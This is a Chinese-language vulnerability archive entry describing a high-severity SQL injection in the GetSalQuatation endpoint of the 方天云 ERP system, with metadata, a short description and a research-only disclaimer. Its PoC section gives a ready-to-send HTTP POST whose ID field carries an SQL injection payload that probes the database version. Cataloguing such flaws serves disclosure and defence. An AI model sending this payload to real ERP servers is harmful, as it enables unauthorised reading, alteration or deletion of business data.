---
title: 方天云ERP系统 /AjaxMethods.asmx/GetSalQuatation SQL 注入漏洞
cve: ''
severity: 高危
type: SQL注入,HW-2024
vendor: ''
product: 方天云ERP系统
published: '2024-08-06'
poc: Public
language: http
source: https://gobysec.net/updates#findersoft
biupoc_url: https://poc.biu.life/ti/gvfiMgdyK9zkqbLWqmhhY08Rzl787cU7A7wNekfsIKbmHbIRbz1R6-eQmxYkIn8kahx9ko-7HmoxWb168dIhXT4W2wWL-z2KtsYTfwQX2lKz8GnutOuf1uYCgD_1zJcx
references: []
---

# 方天云ERP系统 /AjaxMethods.asmx/GetSalQuatation SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/gvfiMgdyK9zkqbLWqmhhY08Rzl787cU7A7wNekfsIKbmHbIRbz1R6-eQmxYkIn8kahx9ko-7HmoxWb168dIhXT4W2wWL-z2KtsYTfwQX2lKz8GnutOuf1uYCgD_1zJcx) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入,HW-2024
- **影响产品**：方天云ERP系统
- **收录日期**：2024-08-06
- **PoC 状态**：Public

## 描述

方天云ERP系统中的GetSalQuatation接口存在SQL注入漏洞。攻击者可以通过构造特殊的输入参数，将恶意的SQL代码注入到数据库查询中，从而窃取、篡改或删除数据库中的数据。

## PoC

```http
POST /AjaxMethods.asmx/GetSalQuatation HTTPS/1.1
Host: 
Content-Type: application/json

{ID:"(SELECT CHAR(113)+CHAR(120)+CHAR(122)+CHAR(112)+CHAR(113)+(CASE WHEN (8725=8725) THEN @@VERSION ELSE CHAR(48) END)+CHAR(113)+CHAR(122)+CHAR(118)+CHAR(106)+CHAR(113))"}
```

独立文件：[`pocs/2024/2024_方天云erp系统-ajaxmethods-asmx-getsalquatation-sql-注入漏洞.http`](../../pocs/2024/2024_方天云erp系统-ajaxmethods-asmx-getsalquatation-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#findersoft
- 无
